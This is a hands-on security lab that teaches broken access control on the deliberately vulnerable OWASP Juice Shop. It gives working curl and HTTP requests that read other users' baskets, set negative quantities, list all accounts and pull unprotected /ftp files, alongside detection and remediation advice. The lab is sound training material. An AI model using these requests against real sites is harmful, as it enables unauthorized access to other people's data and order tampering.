# Lab: Juice Shop Broken Access Control

Walk OWASP Juice Shop's authorization layer end to end — horizontal, vertical and function-level — and read the server source that proves each hole is a missing ownership check rather than a missing login check.

> [!warning] Authorized use only
> Run this only against the disposable target described below, on an isolated host. Bind the
> container to 127.0.0.1 — these applications are deliberately vulnerable, and several ship with
> known-weak credentials.

**Module:** Access-Control-Testing · **Target:** OWASP Juice Shop · **Difficulty:** Intermediate · **Time:** ~75 min · **OWASP:** A01:2021

> [!note] Output in this lab is illustrative
> The Juice Shop instance was **not executed on the authoring host**. Every request below is derived
> from the project's published source and companion guide, and the response bodies are illustrative
> reconstructions, not captured traffic. The *source excerpts* are verbatim from
> `juice-shop/juice-shop` on GitHub. Confirm every response against your own instance before quoting
> it anywhere.

## Objective

Demonstrate four distinct access-control failures in one application and articulate the difference between them:

1. **Horizontal** — read another user's shopping basket through `GET /rest/basket/:id`.
2. **Function-level** — write a value the UI cannot produce, via `PUT /api/BasketItems/:id`.
3. **Vertical** — reach the administration view at `/#/administration` and the user list at `GET /api/Users`.
4. **Unprotected static content** — enumerate `/ftp` and pull a confidential document.

The intended takeaway is that all four survive an authentication check. Juice Shop *does* verify that
you hold a valid token on every one of these routes. What it fails to verify is that the token you
hold belongs to the object you are touching.

## Prerequisites

- Docker installed and a free TCP port on the loopback interface.
- `curl` and `jq` (both present on the authoring host), or HTTPie.
- Familiarity with bearer-token authentication and with reading an SPA's XHR traffic in DevTools.
- Read [[Access-Control-Testing/Access-Control-Vulnerabilities-in-Web-Applications|Access Control Vulnerabilities in Web Applications]] first; this lab assumes the horizontal/vertical vocabulary from that note.

> [!info] No Burp Suite on this host
> Burp Suite is **not installed** on the authoring machine, so this lab is written entirely against
> `curl` plus the browser's own DevTools. If you have Burp, Repeater is a more comfortable driver for
> the same requests — see [[Tooling/Burp-Suite/Burp-Repeater|Burp Repeater]]. The `mitmproxy` binary is installed here and is a
> workable substitute for observing the SPA's XHR calls.

## Environment Setup

The project's README gives the Docker route as `docker pull bkimminich/juice-shop` followed by
`docker run --rm -p 127.0.0.1:3000:3000 bkimminich/juice-shop`, then browsing to
`http://localhost:3000`.

Check the port first. On the authoring host **port 8080 was already occupied**, which is exactly the
class of collision that makes a container appear to start and then be unreachable:

```bash
ss -ltnp | grep -E ':(3000|8080)\s' || echo "3000 and 8080 both free"
```

If 3000 is taken, remap the host side only — the container must keep listening on 3000:

```bash
docker run -d --name juiceshop -p 127.0.0.1:3001:3000 bkimminich/juice-shop
```

Otherwise use the documented port:

```bash
docker run -d --name juiceshop -p 127.0.0.1:3000:3000 bkimminich/juice-shop
```

Wait for the application to finish seeding its SQLite database, then verify it is up:

```bash
until curl -sf -o /dev/null http://127.0.0.1:3000/rest/admin/application-version; do sleep 2; done
curl -s http://127.0.0.1:3000/rest/admin/application-version
```

Export a base URL so the rest of the lab is copy-pasteable:

```bash
export JS=http://127.0.0.1:3000
```

Register **two** accounts through the UI at `${JS}/#/register` — call them `alice@lab.local` and
`bob@lab.local`. You need two, because horizontal access control is only demonstrable when there is
a second tenant to cross into. Log in as each once and add a product to each basket.

## Walkthrough

### Step 1 — authenticate and capture a token

```http
POST /rest/user/login HTTP/1.1
Host: 127.0.0.1:3000
Content-Type: application/json
Content-Length: 54

{"email":"alice@lab.local","password":"Lab-Passw0rd!"}
```

Illustrative response shape (the token is a JWT; the numeric `bid` is the basket id bound to the account):

```json
{
  "authentication": {
    "token": "eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9....",
    "bid": 7,
    "umail": "alice@lab.local"
  }
}
```

Capture it into a shell variable:

```bash
TOKEN=$(curl -s "$JS/rest/user/login" \
  -H 'Content-Type: application/json' \
  -d '{"email":"alice@lab.local","password":"Lab-Passw0rd!"}' \
  | jq -r '.authentication.token')
BID=$(curl -s "$JS/rest/user/login" \
  -H 'Content-Type: application/json' \
  -d '{"email":"alice@lab.local","password":"Lab-Passw0rd!"}' \
  | jq -r '.authentication.bid')
echo "bid=$BID"
```

The companion guide's route to the same value is entirely client-side: log in, open DevTools, and read
the numeric `bid` out of Session Storage. Both are worth doing once — the storage route is what you
will actually use during a timed assessment, because it needs no request at all.

### Step 2 — horizontal: read another user's basket

Juice Shop's basket ids are small sequential integers. Decrement or increment yours:

```http
GET /rest/basket/6 HTTP/1.1
Host: 127.0.0.1:3000
Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9....
```

```bash
curl -s "$JS/rest/basket/$((BID-1))" -H "Authorization: Bearer $TOKEN" | jq '.data.Products[].name'
```

Illustrative response body:

```json
{
  "status": "success",
  "data": {
    "id": 6,
    "UserId": 22,
    "Products": [
      { "id": 1, "name": "Apple Juice (1000ml)", "BasketItem": { "quantity": 3 } }
    ]
  }
}
```

Note `"UserId": 22` — a field belonging to someone who is not you, returned to a token that is
demonstrably Alice's. That mismatch *is* the finding, and it is the sentence you put in the report.

The application source shows exactly why. From `server.ts` in the upstream repository:

```typescript
app.use('/rest/basket/:id', security.isAuthorized())
app.use('/rest/basket/:id/order', security.isAuthorized())
```

`security.isAuthorized()` answers "is this a valid session?". Nothing in that line answers "does
basket `:id` belong to this session?". This is textbook [[Access-Control-Testing/Insecure-Direct-Object-References(IDOR)|Insecure Direct Object References (IDOR)]]:
the identifier is direct, the reference is unvalidated, and authentication is a red herring.

### Step 3 — function-level: write a value the UI cannot produce

Add an item to your own basket through the UI while watching the Network tab; the SPA issues a
`POST /api/BasketItems` and subsequent `PUT /api/BasketItems/{id}` for quantity changes. The UI's
quantity stepper will not go below 1. The API will:

```http
PUT /api/BasketItems/9 HTTP/1.1
Host: 127.0.0.1:3000
Content-Type: application/json
Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9....
Content-Length: 18

{"quantity": -100}
```

```bash
curl -s -X PUT "$JS/api/BasketItems/9" \
  -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' \
  -d '{"quantity": -100}' | jq
```

Then check out. A negative line quantity drives the order total negative — a pure business-logic
consequence of an unvalidated field, which is why this challenge sits at the seam between access
control and [[Access-Control-Testing/Business-Logic-Vulnerabilities|Business Logic Vulnerabilities]].

The constraint the client enforced was a *UI* constraint. Nothing on the server rejected the value.
When you write this up, resist calling it "input validation" — the deeper failure is that the client
was trusted to be the only caller.

### Step 4 — vertical: the administration view

The companion guide's hint for the *Admin Section* challenge is simply: "Knowing it exists, you can
simply guess what URL the admin section might have." The route is `/#/administration`. Because Angular
routing is client-side, browsing there while holding a **customer** token renders the shell; the data
call behind it is what actually matters:

```http
GET /api/Users HTTP/1.1
Host: 127.0.0.1:3000
Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9....
```

```bash
curl -s "$JS/api/Users" -H "Authorization: Bearer $TOKEN" | jq '.data[] | {id, email, role}'
```

Compare against the upstream route table, verbatim:

```typescript
app.get('/api/Users', security.isAuthorized())
app.route('/api/Users/:id')
  .get(security.isAuthorized())
  .put(security.denyAll())
  .delete(security.denyAll())
```

The author clearly *knew* how to lock a verb down — `denyAll()` appears twice in three lines — and
still gated the read with authentication only. A privilege check would look like
`security.isAuthorized('admin')`; there is no role argument anywhere on those lines. Record it as
[[Access-Control-Testing/Unprotected-Admin-Functionality|Unprotected Admin Functionality]] with the response body as evidence.

The same file contains an even blunter example, preserved as a commented-out line in the upstream
source:

```typescript
app.post('/api/Products', security.isAuthorized())
// app.put('/api/Products/:id', security.isAuthorized())
app.delete('/api/Products/:id', security.denyAll())
```

`PUT /api/Products/:id` is left with **no** middleware at all. Any authenticated caller can rewrite a
product record — the mechanism behind the guide's *Product Tampering* challenge, whose documented
solution is to modify a product's description link.

### Step 5 — unprotected static content

The upstream `server.ts` mounts a directory index and adds `/ftp` to `robots.txt`:

```typescript
app.use(robots({ UserAgent: '*', Disallow: '/ftp' }))
...
app.use('/ftp', serveIndexMiddleware, serveIndex('ftp', { icons: true }))
app.use('/ftp(?!/quarantine)/:file', servePublicFiles())
```

A `Disallow` line is a signpost, not a control:

```bash
curl -s "$JS/robots.txt"
curl -s "$JS/ftp/" | grep -oE '[A-Za-z0-9._-]+\.(md|pdf|txt|bak|kdbx)' | sort -u
curl -s "$JS/ftp/acquisitions.md"
```

The companion guide's documented solution for the confidential-document challenge is exactly this:
visit `/ftp`, browse the directory listing, open `/ftp/acquisitions.md`. Note this endpoint needs **no
token whatsoever** — the only unauthenticated finding in the lab, and therefore the highest severity.

## Expected Result

> [!success] Concrete proof
> You should be able to produce, from one customer-level token:
> - A `GET /rest/basket/<not-your-bid>` response whose `data.UserId` differs from your own user id.
> - A `PUT /api/BasketItems/<id>` accepted with `{"quantity": -100}` and a resulting negative order total.
> - A `GET /api/Users` response listing every account in the instance, including `admin@juice-sh.op`.
> - An unauthenticated `GET /ftp/acquisitions.md` returning document contents.
>
> Save the four request/response pairs. The mismatched `UserId` and the un-role-gated `/api/Users`
> body are the two artefacts that make the report unarguable.

## Detection

A defender watching this instance sees a shape, not a signature — every request is well-formed and
authenticated, so no WAF rule fires. What stands out:

- **Sequential object-id sweeps.** One session id touching `/rest/basket/4`, `/5`, `/6`, `/7` in seconds. Alert on *distinct object ids per session per minute* rather than on any single request.
- **Object-id/session mismatch.** The highest-fidelity signal available: log the authenticated principal alongside the id of the object served, and alert whenever they disagree. This is cheap to add and catches IDOR generically.
- **Out-of-band field values.** A `quantity` below zero can never come from the UI. Log rejected-*and-accepted* out-of-range values; the accepted ones are the incidents.
- **Privileged endpoints hit by non-privileged principals.** `GET /api/Users` from a token whose role is `customer`.
- **`/ftp` requests at all.** Anything listed in `robots.txt` should be treated as a honeypot path: a request to it is a strong indicator of directed enumeration.

Juice Shop itself will pop a challenge-solved notification, which is a useful proxy for "the defender
noticed" but is not, of course, real telemetry.

## Remediation

- **Check ownership at the data layer, not the route layer.** `GET /rest/basket/:id` should resolve the basket *by the session's user id*, ideally never accepting an id from the client at all — `GET /rest/basket/mine` cannot be traversed.
- **Deny by default.** Invert the middleware so routes are closed unless explicitly opened. The commented-out `// app.put('/api/Products/:id', ...)` line is only exploitable because the default posture is "open".
- **Separate authentication from authorization in code and in review.** `isAuthorized()` here means *authenticated*; that naming alone invites the bug. A role- or attribute-based check (`requireRole('admin')`) should be a distinct, greppable call.
- **Validate server-side invariants.** `quantity >= 1` belongs in the model, enforced on every write path, not in an Angular form validator.
- **Do not serve a filesystem.** Remove `serveIndex`; serve documents through an authorizing handler that resolves an opaque id to a file and checks entitlement.
- **Test authorization as a matrix.** For each endpoint × role × ownership state, assert the expected status. Burp's Autorize extension automates this — see [[Access-Control-Testing/Autorize-Burp-Suite-extension|Autorize Burp Suite extension]].

## Cleanup

```bash
docker rm -f juiceshop
docker rmi bkimminich/juice-shop      # optional, frees ~1 GB
unset TOKEN BID JS
```

Juice Shop keeps all state inside the container, so removing it resets the application, the seeded
users and the solved-challenge list completely. If you used `--rm` on the run command, `docker stop`
alone is sufficient.

## Troubleshooting

| Symptom | Likely cause | Fix |
| --- | --- | --- |
| `curl: (7) Failed to connect to 127.0.0.1 port 3000` | Container still seeding, or host port already bound | `docker logs juiceshop \| tail`; re-run with `-p 127.0.0.1:3001:3000` |
| `401 Unauthorized` on every `/rest` call | Token expired or `$TOKEN` captured as `null` | `echo $TOKEN`; re-run the login and confirm `jq -r` found `.authentication.token` |
| `GET /rest/basket/<n>` returns an empty `Products` array | That basket exists but is empty | Log in as the second user and add an item, then retry |
| `PUT /api/BasketItems/:id` returns `500` | Wrong `BasketItem` id — the product id is not the basket-item id | Re-read the id from the SPA's own `PUT` in DevTools Network |
| Challenge does not register as solved | Challenge disabled via `EXCLUDE_*` env vars, or the check needs a page refresh | Reload the SPA; confirm no exclusion variables are set on the container |
| `/ftp` returns `404` | Running a hardened fork or a very old image | Re-pull `bkimminich/juice-shop`; verify with `curl -s $JS/robots.txt` |

## References

- OWASP Juice Shop — official repository and README (Docker run instructions): <https://github.com/juice-shop/juice-shop>
- Pwning OWASP Juice Shop — companion guide, Broken Access Control chapter: <https://pwning.owasp-juice.shop/companion-guide/latest/part2/broken-access-control.html>
- Pwning OWASP Juice Shop — appendix of challenge solutions: <https://pwning.owasp-juice.shop/companion-guide/latest/appendix/solutions.html>
- Upstream route table quoted in this lab — `server.ts`: <https://github.com/juice-shop/juice-shop/blob/master/server.ts>
- OWASP Top 10 2021 — A01 Broken Access Control: <https://owasp.org/Top10/A01_2021-Broken_Access_Control/>
- OWASP WSTG — Testing for Authorization: <https://owasp.org/www-project-web-security-testing-guide/>

## Related

- [[Access-Control-Testing/Insecure-Direct-Object-References(IDOR)|Insecure Direct Object References (IDOR)]] — the horizontal failure in Step 2, stated as a technique.
- [[Access-Control-Testing/Unprotected-Admin-Functionality|Unprotected Admin Functionality]] — the vertical failure in Step 4.
- [[Access-Control-Testing/Business-Logic-Vulnerabilities|Business Logic Vulnerabilities]] — why a negative quantity is more than a validation bug.
- [[Access-Control-Testing/Autorize-Burp-Suite-extension|Autorize Burp Suite extension]] — automates the role × endpoint matrix this lab walks by hand.
- OWASP Juice Shop Installation — fuller build options if the Docker image is not suitable.
- [[Practical-Labs/Lab-Juice-Shop-XSS-and-CSP|Lab: Juice Shop XSS and CSP]] — the same target, attacked client-side.
- [[Practical-Labs/Lab-DVWA-CSRF|Lab: DVWA CSRF]] — the complementary case where authentication succeeds but intent is forged.
